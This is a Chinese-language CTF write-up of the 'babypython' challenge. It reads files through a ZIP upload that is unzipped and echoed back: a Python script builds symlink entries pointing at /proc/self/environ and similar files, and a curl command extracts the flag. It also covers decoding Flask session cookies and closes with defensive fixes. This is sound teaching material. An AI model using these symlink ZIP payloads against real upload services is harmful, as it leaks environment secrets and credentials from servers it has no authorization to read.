---
title: "国赛总决赛复现 babypython：ZIP 符号链接读 /proc/self/environ，绕过 admin 拿 flag"
date: 2026-12-02 20:00:00
updated: 2026-12-02 20:00:00
categories:
  - CTF
  - Web
  - 文件上传
tags:
  - 文件上传
  - ZIP 符号链接
  - 任意文件读取
  - /proc
  - 环境变量泄露
  - Flask
  - uWSGI
  - openresty
  - flask-unsign
  - Python
  - 国赛
description: 页面说想听秘密就得先成为 admin，但真正的突破口是只收 Zip 的上传口：服务端用 unzip 解压后回显文件内容。只要在 Zip 里塞一个 external_attr 带 S_IFLNK 的条目，unzip 就会把它还原成真正的符号链接；应用再一读，内核就替我们打开 /proc/self/environ。uWSGI 的 worker 继承了启动时的环境变量，FLAG 就躺在里面。本文也讲清楚 Python zipfile 为什么复现不了、uWSGI 的进程模型，以及二进制回显怎么处理。
difficulty: 入门
topic: 文件上传
series: 文件上传
series_order: 4
guide:
  - id: upload-basics
    heading: "先看题：一个只收 Zip 的上传口"
  - id: tech-fingerprint
    heading: "从响应头认出技术栈"
  - id: cookie-trust
    heading: "Flask Session 里写着 username=guest"
  - id: zip-symlink
    heading: "ZIP 符号链接：让解压替我们造一个文件指针"
  - id: zip-external-attr
    heading: "用 Python 造一个带符号链接的 Zip"
  - id: procfs
    heading: "读什么：/proc 和 /sys 的信息金矿"
  - id: uwsgi-env
    heading: "为什么 environ 里有 flag：uWSGI 的进程模型"
  - id: arbitrary-read
    heading: "上传、解压，从二进制回显里捞出 flag"
permalink: 2026/12/02/web-ctf-babypython/
---

{% note primary %}
**一分钟速览**

- **难度**：入门（会一点 Python 和 Linux 文件系统会更顺）
- **考点**：ZIP 符号链接、`external_attr`、`/proc/self/environ`、uWSGI 进程模型、任意文件读取、二进制回显处理
- **入口**：`/upload`，只收 Zip，解压后把文件内容回显出来
- **指纹**：响应头 `Server: openresty`，Cookie 是 Flask 的 `session`
- **关键构造**：`zi.create_system = 3` + `zi.external_attr = (stat.S_IFLNK | 0o777) << 16`
- **读取目标**：`/sys/class/net/eth0/address`（验证）、`/proc/self/cmdline`（找程序）、`/proc/self/environ`（找 FLAG）
- **关键前提**：解压器必须会把 ZIP 里的条目还原成符号链接，`unzip` 可以，Python 的 `zipfile` 不行
- **结果**：`FLAG=CTF2{0e56a421-ea35-41d1-838c-a0e431a41bdb}`
- **思考题**：文中有 13 道，答案默认折叠，建议先自己想一遍
{% endnote %}

{% note info %}
**阅读说明**

- **前置知识**：HTTP 请求与响应、Linux 文件系统（符号链接、`/proc`）、Python 基础、Flask 的 session 大概是什么
- **工具**：浏览器开发者工具、`flask-unsign`、Python 的 `zipfile` / `stat`、`unzip`、`curl`、`strings`、`grep`
- **环境**：Linux（Kali / Ubuntu）。文中的靶场地址是当时的临时环境，现在多半已经失效，请换成自己的靶场或本地环境
- **知识点索引**：每个章节标题下面的 `01 文件上传基础 Lv.2` 小标签，对应页面上方“做题指引”星图里的浮动小球。点小球会跳到对应章节并高亮
- 本文所有操作仅用于**授权靶场和本地环境**，请勿对未授权的目标做任何测试
{% endnote %}

{% note default %}
**做题路线**

`看页面` → `传普通文件被拒` → `传 Zip 看回显` → `看响应头和 Cookie 认技术栈` → `flask-unsign 解码 session` → `想清楚“解压 + 回显”能干什么` → `构造带符号链接的 Zip` → `unzip 还原软链` → `读 /proc/self/environ` → `strings | grep -a` → flag
{% endnote %}

## 先看题：一个只收 Zip 的上传口

<p class="kp-index"><span class="kp-index__no">01</span><span class="kp-index__name">文件上传基础</span><span class="kp-index__lv">Lv.2</span></p>

打开页面，只有一句话和一个上传框：

![上传页面](01-upload-page.png)

*图 1：`Hello, guest.`，想听秘密得先成为 admin，下面是一个文件选择框和 Submit*

先按最普通的思路试：传一个文本文件。服务端不收，只认 Zip。换成 Zip 之后，页面直接把解压出来的内容回显了：

![Zip 回显](02-zip-echo.png)

*图 2：Zip 里放了一个内容为 `ffffffffff` 的文件，响应体就是 `ffffffffff`*

看一下响应头：

![响应头](03-response-headers.png)

*图 3：`HTTP/2 200`、`Server: openresty`、`Content-Type: text/html; charset=utf-8`、`Content-Length: 11`*

到这一步，已经能拼出服务端的大致行为：

| 输入 | 服务端行为 | 现象 |
| --- | --- | --- |
| 普通文件 | 拒绝 | 提示只收 Zip |
| Zip | 解压，逐个读取文件内容 | 把内容拼起来返回 |
| Zip 里的普通文件 | 当普通文件读 | 原样回显 |

“**解压 + 读取 + 回显**”这三个动作凑在一起，就是一个很危险的组合：解压让攻击者决定磁盘上出现什么文件，读取又让攻击者拿到文件内容。如果服务端在读取时**跟随符号链接**，我们就可以让“读文件”变成“读任意文件”。

后面要做的，就是验证这一点。

{% note think **思考 01｜为什么“只收 Zip + 解压回显”是危险组合？** %}
单独看，每个功能都不算漏洞：

- 只收 Zip：限制上传类型；
- 解压：方便用户批量上传；
- 回显：告诉用户解压结果。

但解压会把 **ZIP 里记录的文件系统元数据**原样还原到服务器上，其中就包括文件类型。攻击者可以在 Zip 里放一个“符号链接”条目，解压器一还原，磁盘上就多了一个指向任意路径的链接。应用再按文件名去读，`open()` 会跟随这个链接，读到的就是链接目标。

一句话：**上传的是压缩包，落地的是文件系统对象。** 只要解压器信任包里的类型信息，攻击者就能借它造出自己造不出来的文件。
{% endnote %}

## 从响应头认出技术栈

<p class="kp-index"><span class="kp-index__no">02</span><span class="kp-index__name">技术栈识别</span><span class="kp-index__lv">Lv.2</span></p>

响应里有两个很有用的信号。

第一个是 `Server: openresty`。openresty 本质上是 **nginx + Lua**，通常放在最前面做反向代理、静态资源、限流之类的工作。它只能说明“前面站着一个 nginx”，不能直接说明后端语言。

第二个是 Cookie：

![Flask session](04-session-cookie.png)

*图 4：`Cookie: session=eyJ1c2VybmFtZSI6Imd1ZXN0In0...`，这是 Flask 的签名 session*

Flask 的 session cookie 长这样：

```text
base64url(JSON 数据).时间戳.HMAC 签名
```

`eyJ1c2VybmFtZSI6Imd1ZXN0In0` 这一段 base64 解码后就是 `{"username":"guest"}`。看到这种格式，基本可以确定后端是 **Flask**。

再结合常见的 Python 部署方式，架构大概率是：

![架构](06-architecture.png)

*图 5：用户浏览器 → Nginx / openresty 反向代理 → uWSGI 应用服务器 → Flask 应用*

这个推断在后面的 `/proc/self/cmdline` 里会被证实：进程命令行里能看到 `uwsgi`。现在先记住这个结构，第 7 节会解释它为什么和 flag 有关。

{% note think **思考 02｜只看 `Server: openresty` 能确定后端是 Python 吗？** %}
不能。

`Server` 头描述的是**直接返回响应的那一层**。这里最前面是 openresty，它完全可以把请求转发给 PHP、Java、Go、Python 的任何后端，响应头里仍然只写 `openresty`。

真正有用的信号是 Cookie 的格式：`session=base64.timestamp.hmac` 是 Flask / itsdangerous 的典型格式。再结合报错页、静态资源路径、`/proc/self/cmdline`，才能把技术栈钉死。

指纹识别永远是**多条证据交叉**，不要只凭一个头下结论。
{% endnote %}

## Flask Session 里写着 username=guest

<p class="kp-index"><span class="kp-index__no">03</span><span class="kp-index__name">Cookie 信任</span><span class="kp-index__lv">Lv.3</span></p>

把 Cookie 里的 session 解出来：

![flask-unsign 解码](05-flask-unsign.png)

*图 6：`flask-unsign --decode --cookie '...'` 输出 `{'username': 'guest'}`*

命令是：

```bash
flask-unsign --decode --cookie 'eyJ1c2VybmFtZSI6Imd1ZXN0In0.HfFkaA.Nvg66wcP7CNoZ2cdTAec1gJVvQ'
```

结果：

```text
{'username': 'guest'}
```

页面上那句 “you should become admin first”，对应的判断大概就是：

```python
if session.get('username') == 'admin':
    return secret
```

现在有两条路：

| 路线 | 需要什么 | 难点 |
| --- | --- | --- |
| 伪造 admin | Flask 的 `SECRET_KEY` | key 要够弱、能爆破；否则签不出来 |
| 绕过 admin | 任意文件读取 | 不需要碰 session，直接读服务器上的文件 |

`flask-unsign --decode` 只是**解码**，不是伪造。它把 base64 的 payload 拆出来给你看，不需要 secret key；但要重新签一个 `username=admin` 的 cookie，就必须知道 `SECRET_KEY`。

这题我们走第二条：不跟 admin 检查纠缠，直接用 Zip 符号链接读文件。

{% note think **思考 03｜为什么 `flask-unsign --decode` 不需要 secret key？** %}
因为 Flask session 的 payload **不是加密的，只是签名**。

```text
base64url({"username":"guest"}).时间戳.HMAC
```

- 第一部分是明文 JSON 的 base64url，谁都能解开；
- 第三部分是签名，用来防篡改；
- `--decode` 只做第一步，当然不需要 key。

`--unsign` / `--sign` 才需要 key：前者拿字典去爆破，后者用已知 key 重新签名。**能读 ≠ 能改。**
{% endnote %}

{% note think **思考 04｜如果只走“伪造 admin”这条路，可能卡在哪？** %}
三个地方：

1. **secret key 不够弱**：`flask-unsign --unsign --wordlist` 本质是字典爆破，key 是随机长串就爆不出来；
2. **payload 结构不对**：Flask 的 session 由 `itsdangerous` 签名，序列化格式、时间戳、盐都要对，手搓容易失败；
3. **没有源码**：不知道 admin 判断到底读哪个字段，是 `username`、`role` 还是别的。

这题有任意文件读取，读一下 `/proc/self/environ` 或应用源码，往往能直接看到 `SECRET_KEY` 和判断逻辑。**先拿信息，再决定要不要伪造**，比一上来硬爆 key 稳得多。
{% endnote %}

## ZIP 符号链接：让解压替我们造一个文件指针

<p class="kp-index"><span class="kp-index__no">04</span><span class="kp-index__name">ZIP 符号链接</span><span class="kp-index__lv">Lv.4</span></p>

先复习一下符号链接。Linux 下：

```bash
echo "secret data" > secret.txt
ln -s secret.txt link.txt
ls -l
```

目录结构变成：

```text
.
├── secret.txt
└── link.txt -> secret.txt
```

`link.txt` 不是副本，它只是一个“指针”，内容是目标路径。读它的时候，内核会顺着指针找到 `secret.txt`：

```bash
cat link.txt        # 输出 secret data
readlink link.txt   # 输出 secret.txt
```

ZIP 格式完全可以记录这种文件。一个 ZIP 条目除了文件名和数据，还带**外部属性**（`external_attr`），Unix 下高 16 位就是文件模式。把模式标成 `S_IFLNK`，数据写成目标路径，这个条目在语义上就是一个符号链接：

```text
rd.zip
├── mac      -> /sys/class/net/eth0/address
├── cmdline  -> /proc/self/cmdline
└── environ  -> /proc/self/environ
```

如果服务端用 `unzip` 这类**会还原 Unix 文件属性**的工具解压，磁盘上就会出现真正的符号链接：

```text
/tmp/upload/xxxx/
├── mac      -> /sys/class/net/eth0/address
├── cmdline  -> /proc/self/cmdline
└── environ  -> /proc/self/environ
```

应用接下来按文件名读取并回显，`open(".../environ")` 会跟随链接，读到的就是 `/proc/self/environ`。**我们传的是压缩包，服务端替我们建了一个指向任意文件的指针。**

这和 **Zip Slip** 不是一回事：

| 漏洞 | 利用方式 | 结果 |
| --- | --- | --- |
| Zip Slip | 条目名写成 `../../etc/cron.d/x` | 路径穿越，写到解压目录之外 |
| Zip 符号链接 | 条目类型标成 `S_IFLNK`，内容是目标路径 | 解压出软链，读取时跟随到任意文件 |

这里有一个**非常关键的复现细节**：Python 自带的 `zipfile.extractall()` **不会**还原符号链接。它会把 `S_IFLNK` 条目当成普通文件，把“目标路径”写成文件内容：

```text
python zipfile: environ islink=False content=b'/proc/self/environ'
unzip:          environ islink=yes  target=/proc/self/environ
```

所以：

- 靶场能打通，说明服务端用的是 `unzip`、`bsdtar`、`7z` 或 libarchive 这类会还原软链的解压方式；
- 如果你本地用 Python `zipfile` 复现，看到的只会是一行路径字符串，不是文件内容；
- 想本地验证，老老实实用 `unzip rd.zip -d out`，再 `ls -l out`。

{% note think **思考 05｜为什么 Python 的 `zipfile` 不还原符号链接？** %}
因为 `zipfile` 的定位是“读写 ZIP 里的数据”，不是“还原一个完整的 Unix 文件系统”。它的 `_extract_member()` 对每个条目都是：

```python
with open(targetpath, "wb") as target:
    shutil.copyfileobj(source, target)
```

不管条目记录的是什么文件类型，统一当普通文件写。`external_attr` 里的 `S_IFLNK` 位被忽略了。

这既是兼容性选择，也是安全选择：如果默认还原软链，`extractall()` 很容易被做成任意文件读写。需要软链语义时，得自己解析 `external_attr` 并调用 `os.symlink()`。
{% endnote %}

{% note think **思考 06｜如果服务端偏偏用的就是 Python `zipfile`，这个 payload 会怎样？** %}
它会在解压目录里生成一个**普通文件**，文件内容就是字符串 `/proc/self/environ`。应用读取并回显时，你看到的是这行路径，不是环境变量。

这时候符号链接这一招就失效了，得换思路：

- 看有没有 Zip Slip（条目名 `../`）能覆盖模板、配置或静态文件；
- 看解压后有没有“按文件名拼接路径”的地方，能不能配合路径穿越；
- 找别的任意文件读取点，比如下载接口、日志接口、模板加载。

所以打之前先判断解压器，别把 `unzip` 的行为默认套到所有服务端上。
{% endnote %}

## 用 Python 造一个带符号链接的 Zip

<p class="kp-index"><span class="kp-index__no">05</span><span class="kp-index__name">ZIP 外部属性</span><span class="kp-index__lv">Lv.4</span></p>

用 Python 的 `zipfile` 手工写条目：

```python
import zipfile, stat

def add_symlink(zf, linkname, target):
    zi = zipfile.ZipInfo(linkname)
    zi.create_system = 3                                  # Unix
    zi.external_attr = (stat.S_IFLNK | 0o777) << 16       # 文件类型 + 权限，放到高 16 位
    zi.compress_type = zipfile.ZIP_STORED                 # 软链目标很短，不压缩
    zf.writestr(zi, target.encode())                      # 数据就是目标路径

links = {
    "mac":     "/sys/class/net/eth0/address",
    "cmdline": "/proc/self/cmdline",
    "environ": "/proc/self/environ",
}

with zipfile.ZipFile("rd.zip", "w") as z:
    for name, target in links.items():
        add_symlink(z, name, target)
```

逐行拆开看。

### `create_system = 3`

ZIP 的每个条目都有一个 “version made by” 字段，高字节表示创建它的操作系统：

| 值 | 系统 |
| --- | --- |
| `0` | MS-DOS / FAT |
| `3` | Unix |

`external_attr` 怎么解释，取决于这个字段。设成 `3`，解压器才会把高 16 位当成 Unix 文件模式；设成 `0`，它可能按 DOS 属性解释，符号链接就没了。

### `external_attr = (stat.S_IFLNK | 0o777) << 16`

`external_attr` 是 32 位字段。Unix 下，文件模式放在**高 16 位**，低 16 位留给 DOS 属性。所以要先组合模式，再左移 16 位。

`stat.S_IFLNK` 是文件类型位，表示“符号链接”；`0o777` 是权限位：

| 位 | 含义 |
| --- | --- |
| Owner `7` | 读、写、执行 |
| Group `7` | 读、写、执行 |
| Others `7` | 读、写、执行 |

按位或得到 `0o120777`：

```text
0o120000   S_IFLNK（符号链接）
| 0o777    权限
= 0o120777
<< 16     放到 external_attr 的高 16 位
```

> 小细节：Linux 上符号链接的权限位其实被忽略，永远是 `lrwxrwxrwx`。这里写 `0o777` 是惯例，真正决定“它是软链”的是 `S_IFLNK` 这个类型位。

### `compress_type = ZIP_STORED`

符号链接的数据就是目标路径，通常只有几十字节，没必要压缩。用 `ZIP_STORED` 最接近 `unzip` 的预期：解压时直接拿这段数据去 `symlink()`。

### `zf.writestr(zi, target.encode())`

普通文件这里写的是文件内容；符号链接这里写的是**目标路径**。别写成 `secret.txt` 的内容，写 `secret.txt` 这个路径本身。

{% note think **思考 07｜为什么权限写 `0o777`，而不是 `0o644`？** %}
因为对符号链接来说，权限位基本没有意义。

Linux 创建软链时，权限固定是 `0777`，`chmod` 也改不了它（`chmod` 会作用到目标文件上）。解压器判断“这是不是软链”看的是 `S_IFLNK` 类型位，不是 `rwx`。

写 `0o644` 大概率也能被识别成软链，但 `0o777` 是社区里最常见的写法，和 `ln -s` 创建出来的结果一致，少一个变量。
{% endnote %}

{% note think **思考 08｜如果 `create_system` 保持默认的 `0`，会怎样？** %}
`external_attr` 会被当成 DOS 属性来解释，高 16 位里的 `0o120777` 不会被识别成 Unix 文件模式。解压器会把它当普通文件，把目标路径写成文件内容。

`create_system` 和 `external_attr` 是一对：**一个声明“用 Unix 语义解释”，一个提供 Unix 模式位。** 只改其中一个，符号链接都建不出来。
{% endnote %}

## 读什么：/proc 和 /sys 的信息金矿

<p class="kp-index"><span class="kp-index__no">06</span><span class="kp-index__name">/proc 信息读取</span><span class="kp-index__lv">Lv.3</span></p>

能读任意文件之后，问题变成“读哪个”。

这次放了三个目标：

| 文件名 | 链接目标 | 用途 |
| --- | --- | --- |
| `mac` | `/sys/class/net/eth0/address` | 验证软链是否生效，输出是一串 MAC 地址，安全、无副作用 |
| `cmdline` | `/proc/self/cmdline` | 看进程启动命令，确认 `uwsgi`、应用路径、配置 |
| `environ` | `/proc/self/environ` | 看环境变量，flag 通常在里面 |

### `/sys/class/net/eth0/address`

这是网卡的 MAC 地址，只读、无害。如果回显里出现类似 `02:42:ac:11:00:02` 的字符串，说明：

1. 服务端确实把 ZIP 条目还原成了符号链接；
2. 应用读取时确实跟随了链接；
3. 我们可以继续读别的文件。

它相当于一个“探针”，先确认漏洞成立，再去碰敏感文件。

### `/proc/self/cmdline`

`/proc` 是内核暴露给用户态的窗口，每个进程一个目录：

```text
/proc/<pid>/
```

`/proc/self` 是一个魔法链接，指向**当前正在解析这个路径的进程**。`cmdline` 是启动命令行，用 `\0` 分隔：

```text
uwsgi\0--ini\0app.ini\0
```

它能告诉我们：应用服务器是什么、配置文件在哪、工作目录大概在哪。

### `/proc/self/environ`

`environ` 是进程的环境变量，同样是 `\0` 分隔的 `KEY=VALUE`：

```text
PATH=/usr/local/bin:...\0FLAG=CTF2{...}\0...
```

flag 如果是在启动时通过环境变量注入的，这里就能直接看到。

其他常用的 `/proc/self/*`：

| 路径 | 内容 |
| --- | --- |
| `cwd` | 进程工作目录（软链） |
| `exe` | 可执行文件（软链） |
| `root` | 进程根目录（软链） |
| `maps` | 内存映射，能看到加载了哪些库、路径 |
| `mountinfo` | 挂载信息 |
| `status` | 进程状态、UID、GID |
| `fd/` | 打开的文件描述符 |
| `net/` | 该进程网络命名空间下的网络信息 |

{% note think **思考 09｜为什么先读 `/sys/class/net/eth0/address`，不直接读 `environ`？** %}
两个原因：

1. **验证链路**：MAC 地址是一眼能认出来的格式，读到它就说明软链和读取都成立；读不到也能尽早发现“解压器不还原软链”或“eth0 不存在”；
2. **降低副作用**：MAC 是只读的公开信息，不会触发告警，也不会像读 `/etc/shadow` 那样直接失败。

打任意文件读取时，先用一个“确定存在、内容可识别、无敏感副作用”的文件做探针，是很实用的习惯。
{% endnote %}

{% note think **思考 10｜`/proc/self` 里的 `self` 到底是谁？** %}
是**打开这个路径的那个进程**。

- 如果 Flask 应用用 `open()` 读文件，`self` 就是 uWSGI 的 worker；
- 如果应用用 `os.popen("cat ...")` 读，`self` 就是 `cat` 进程；
- 不管是谁，它都是 uWSGI 的后代，环境变量从 master 一路继承下来。

所以 `/proc/self/environ` 读到的不是“服务器的全局环境”，而是“当前读文件这个进程的环境”。这也解释了为什么 flag 在环境变量里时，换哪个子进程读都能读到。
{% endnote %}

## 为什么 environ 里有 flag：uWSGI 的进程模型

<p class="kp-index"><span class="kp-index__no">07</span><span class="kp-index__name">uWSGI 环境变量</span><span class="kp-index__lv">Lv.4</span></p>

再回到架构图：

```text
用户浏览器
   ↓
Nginx / openresty        反向代理
   ↓
uWSGI                    应用服务器，管理 worker
   ↓
Flask Application        执行 Python 业务逻辑
```

uWSGI 启动时通常是这样的：

```bash
uwsgi --ini app.ini
```

master 进程读取配置、绑定端口，然后 `fork()` 出一批 worker。请求真正由 worker 里的 Flask 应用处理。

如果部署时 flag 是通过环境变量注入的，比如：

```bash
export FLAG='CTF2{...}'
uwsgi --ini app.ini
```

那么进程树大概是这样：

```text
PID 1000: uwsgi master        environ 里有 FLAG
    |
    | fork()
    |
    +---- PID 1001: uwsgi worker     继承 FLAG
                 |
                 | os.popen("cat ...")
                 |
                 +---- PID 1002: sh   继承 FLAG
                            |
                            +---- PID 1003: cat   继承 FLAG
```

Linux 里，`fork()` 创建的子进程会**继承父进程的环境变量**；`execve()` 执行新程序时，如果没有显式替换环境，也会继续传下去。所以从 master 到 worker、再到 `sh`、`cat`，`FLAG` 一直在环境里。

我们的软链指向 `/proc/self/environ`，无论最终是谁打开它，读到的环境里都有 `FLAG`。

另一种常见写法是在 uWSGI 配置里加：

```ini
env = FLAG=CTF2{...}
```

uWSGI 会把这类变量设置到应用进程的环境里；具体是否出现在 `/proc/self/environ`，取决于它是启动前 `export` 还是在进程内 `setenv`。**最稳的情况还是启动前 export**，初始环境块里一定有。

{% note think **思考 11｜为什么 flag 放在环境变量里，比放在文件里更危险？** %}
因为环境变量会被**所有后代进程继承**。

- 只要有一个任意文件读取，读 `/proc/self/environ` 就能拿到；
- 进程崩溃、打日志、上报监控时，环境变量可能被一起带出去；
- 子进程（`sh`、`cat`、`curl`）都带着它，攻击面比一个文件大得多。

相对地，flag 放在一个权限 600 的文件里，至少还要求读取进程有对应权限、路径也得对。环境变量则是“每个子进程都随身携带的一份副本”。

所以生产环境里，密钥、flag、数据库密码这类东西，能放密钥管理服务就别放环境变量。
{% endnote %}

{% note think **思考 12｜如果 `environ` 里没有 FLAG，接下来读什么？** %}
按信息量从高到低试：

1. `/proc/self/cmdline` + `/proc/self/cwd`：确认应用路径和工作目录，去找源码；
2. 应用源码：flag 可能是从某个文件读的，路径就写在代码里；
3. `/flag`、`/app/flag`、`/home/*/flag` 这类常见路径；
4. `/proc/1/environ`：主进程的环境，有时 flag 只在 master 里；
5. `/proc/self/mountinfo`：看有没有挂载进来的 secret 卷。

任意文件读取的价值不只是“读 flag”，更是“读配置、读源码、读进程信息”，然后顺着线索找 flag。
{% endnote %}

## 上传、解压，从二进制回显里捞出 flag

<p class="kp-index"><span class="kp-index__no">08</span><span class="kp-index__name">任意文件读取</span><span class="kp-index__lv">Lv.4</span></p>

Zip 构造好之后，用 `curl` 上传。表单字段名从页面上看不出来，抓包或者试一下就知道是 `the_file`：

```bash
curl -s --output - \
  -F "the_file=@rd.zip" \
  "http://cd81df9ed1dcfe6a0394966e.http-ctf2.dasctf.com/upload" \
  | strings | grep -a FLAG
```

结果：

![拿到 flag](07-flag.png)

*图 7：`FLAG=CTF2{0e56a421-ea35-41d1-838c-a0e431a41bdb}`*

几个参数解释一下：

| 参数 | 作用 |
| --- | --- |
| `-s` | 静默模式，不打印进度条 |
| `--output -` | 把响应体写到 stdout（等价于 `-o -`） |
| `-F "the_file=@rd.zip"` | multipart 上传，字段名 `the_file`，`@` 表示读本地文件 |
| `strings` | 从二进制里提取可打印字符串 |
| `grep -a` | 把输入当文本处理，避免 `Binary file matches` |

为什么要 `strings`？因为 `/proc/self/cmdline` 和 `/proc/self/environ` 都是 `\0` 分隔的：

```text
uwsgi\0--ini\0app.ini\0PATH=/...\0FLAG=CTF2{...}\0
```

HTTP 响应里带着这些 `\0`，直接看是一堆乱码。`strings` 会把连续的可见字符切成一行一行，`FLAG=...` 就露出来了。

不用 `strings` 也行，把 `\0` 换成换行：

```bash
curl -s --output - -F "the_file=@rd.zip" "http://.../upload" \
  | tr '\0' '\n' | grep FLAG
```

或者用 Python 收原始字节再正则：

```python
import re, requests
r = requests.post("http://.../upload", files={"the_file": open("rd.zip", "rb")})
print(re.search(rb"FLAG=CTF2\{[^}]*\}", r.content).group().decode())
```

{% note think **思考 13｜为什么 `grep FLAG` 有时只输出 `Binary file (standard input) matches`？** %}
GNU grep 会检测输入里有没有 `\0`。一旦认为是二进制，它默认不打印匹配行，只告诉你“匹配到了”。

`grep -a`（`--text`）强制把输入当文本，逐行匹配并输出。`strings` 已经先把 `\0` 去掉了，但管道里可能还有别的控制字符，所以 `grep -a` 更稳。

同类参数还有 `grep -I`（忽略二进制），但那是“跳过”，不是“当文本读”，别用错。
{% endnote %}

## 知识点补充

### 1. ZIP 里的 `external_attr` 到底在哪

ZIP 文件有两个目录结构：

| 结构 | 作用 |
| --- | --- |
| Local file header | 每个条目开头，记录文件名、压缩方式、数据 |
| Central directory | 文件末尾，记录所有条目的元数据，解压器主要看这里 |

`external_attr` 在 central directory 的条目里，32 位：

```text
高 16 位：Unix 文件模式（类型 + 权限）
低 16 位：DOS 属性
```

配合 “version made by” 的高字节（`create_system`），解压器才知道这 16 位该怎么解释。`unzip -v rd.zip` 或 `zipinfo -v rd.zip` 能看到类似这样的信息：

```text
apparent file type:                  binary
Unix file attributes (120777 octal): lrwxrwxrwx
MS-DOS file attributes (00 hex):     none
```

`120777` 里的 `12` 就是 `S_IFLNK`，后面的 `0777` 是权限；`lrwxrwxrwx` 的第一个字符 `l` 就是 link。看到这一行，说明条目已经被正确标成符号链接。

### 2. 符号链接、硬链接与 `open`

| 类型 | 本质 | 跨文件系统 | 删除目标后 |
| --- | --- | --- | --- |
| 符号链接 | 一个存着目标路径的特殊文件 | 可以 | 变成悬空链接 |
| 硬链接 | 指向同一个 inode 的另一个目录项 | 不可以 | 另一个名字仍可访问 |

`open()` 默认跟随符号链接；不想跟随要用 `O_NOFOLLOW`。应用做“解压后读取”时，如果没检查 `lstat` / 没限制路径，就会顺着链接读到解压目录之外。

### 3. Python `zipfile` vs `unzip`

| 工具 | 是否还原软链 | 说明 |
| --- | --- | --- |
| Info-ZIP `unzip` | 是 | 按 Unix 模式位还原，`symlink()` |
| Python `zipfile` | 否 | 一律当普通文件写，内容是目标路径 |
| `bsdtar` / `7z` | 视版本和参数 | 有的默认还原，有的需要开关 |

这也是复现时最容易翻车的地方：payload 没问题，本地用 Python 解压看到的是路径字符串，就以为打不通。**先确认服务端的解压方式。**

### 4. `/proc` 文件系统速查

| 路径 | 内容 | 备注 |
| --- | --- | --- |
| `/proc/self` | 当前进程的魔法链接 | 谁打开就指向谁 |
| `/proc/self/cmdline` | 启动命令行 | `\0` 分隔 |
| `/proc/self/environ` | 环境变量 | `\0` 分隔，初始环境 |
| `/proc/self/cwd` | 工作目录 | 软链 |
| `/proc/self/exe` | 可执行文件 | 软链 |
| `/proc/self/root` | 进程根目录 | 软链，容器里很有用 |
| `/proc/self/maps` | 内存映射 | 看加载的库和路径 |
| `/proc/self/fd/` | 文件描述符 | 可能读到已打开的日志、配置 |
| `/proc/1/environ` | PID 1 的环境 | 容器里的主进程 |

注意：`/proc/self/environ` 反映的是进程启动时的初始环境块；进程运行中通过 `setenv()` 新加的变量不一定出现在这里。flag 如果是启动前 `export` 的，最稳。

### 5. uWSGI / Nginx / Flask 的分工

| 层 | 角色 | 和本题的关系 |
| --- | --- | --- |
| Nginx / openresty | 反向代理、静态资源、TLS | `Server: openresty` 的来源 |
| uWSGI | 应用服务器，管理 worker 进程 | 进程树的上游，环境变量的源头 |
| Flask | 业务逻辑 | 处理 `/upload`，解压、读文件、回显 |

uWSGI 的 worker 是 master `fork()` 出来的，环境变量一路继承。即使应用再 `popen()` 出 `sh`、`cat`，环境也还在。

### 6. Flask session 与 flask-unsign

```text
session = base64url(payload) + "." + timestamp + "." + HMAC
```

| 操作 | 命令 | 需要 key |
| --- | --- | --- |
| 解码 | `flask-unsign --decode --cookie ...` | 不需要 |
| 爆破签名 | `flask-unsign --unsign --cookie ... --wordlist ...` | 需要字典，不需要预先知道 key |
| 重新签名 | `flask-unsign --sign --cookie "{'username':'admin'}" --secret ...` | 需要 key |

session 是**签名**不是加密，所以 payload 永远可读；安全性完全依赖 `SECRET_KEY` 不泄露。

### 7. 二进制回显的几种处理方式

| 方式 | 命令 | 适合 |
| --- | --- | --- |
| 提取字符串 | `strings` | 快速看 `KEY=VALUE` |
| 换行替换 | `tr '\0' '\n'` | 保留完整内容 |
| 十六进制 | `xxd` / `hexdump -C` | 精确定位字节 |
| 正则 | Python `re.search(rb"...")` | 脚本化、批量 |

## 几个容易踩的坑

| # | 坑 | 现象 | 正确做法 |
| --- | --- | --- | --- |
| 1 | 传普通文件 | 被“只收 Zip”拦下 | 先打一个正常 Zip 看回显 |
| 2 | Zip 里放普通文件 | 只能回显自己写的内容 | 需要构造 `S_IFLNK` 条目 |
| 3 | 忘记 `create_system = 3` | 解压成普通文件，回显路径字符串 | 声明 Unix 语义 |
| 4 | 忘记 `<< 16` | 模式位跑到低 16 位，软链不生效 | `external_attr` 高 16 位放 Unix 模式 |
| 5 | 用 Python `zipfile` 本地复现 | 看到的是 `/proc/self/environ` 这行字 | 用 `unzip` / `bsdtar` 验证 |
| 6 | 目标文件不存在 | `unzip` 报 `symlink error` 或跳过 | 先用确定存在的文件做探针 |
| 7 | `/sys/class/net/eth0` 不存在 | 读不到 MAC | 用 `/proc/net/dev` 看接口名，或换目标 |
| 8 | 直接用 `grep FLAG` | 只提示 `Binary file matches` | `grep -a` 或先 `strings` |
| 9 | 表单字段名写错 | 上传失败 / 400 | 抓包确认 `the_file` |
| 10 | 忘记 `--output -` | 二进制刷屏，终端乱码 | 输出到 stdout 再接管道 |
| 11 | 把 session 解码当成伪造 | 改了 Cookie 还是 guest | 解码不需要 key，签名才需要 |
| 12 | 只盯着 `environ` | 读不到就放弃 | 读 `cmdline` / `cwd` / 源码，顺线索找 flag |

## 完整流程速查

| 步骤 | 目的 | 操作 | 结果 |
| --- | --- | --- | --- |
| 1 | 找入口 | 打开页面，看上传框 | `/upload`，只收 Zip |
| 2 | 看行为 | 传一个正常 Zip | 解压并回显内容 |
| 3 | 认技术栈 | 看响应头、Cookie | openresty + Flask |
| 4 | 解码 session | `flask-unsign --decode` | `{'username': 'guest'}` |
| 5 | 想利用 | 解压 + 读取 + 回显 | 符号链接 → 任意文件读取 |
| 6 | 造 Zip | `create_system=3` + `S_IFLNK<<16` | 三个软链条目 |
| 7 | 上传 | `curl -F the_file=@rd.zip` | 回显二进制内容 |
| 8 | 取 flag | `strings \| grep -a FLAG` | `FLAG=CTF2{...}` |

## 顺手聊聊怎么防

这道题的防线几乎每一层都缺了一块：

| 优先级 | 措施 | 说明 |
| --- | --- | --- |
| ★★★ | **解压时禁止符号链接** | 解析条目时检查 `S_IFLNK`，直接跳过；或解压后 `lstat` 校验 |
| ★★★ | **解析后的真实路径必须在解压目录内** | `realpath()` 后判断前缀，防软链 + 路径穿越 |
| ★★★ | **不要把秘密放环境变量** | 用密钥管理服务 / 受限文件，减少 `/proc/self/environ` 的价值 |
| ★★☆ | **上传目录不可执行、不可被应用直接读取** | 与 Web 根目录、模板目录隔离 |
| ★★☆ | **不要回显解压内容** | 只返回成功/失败，别把文件内容拼进响应 |
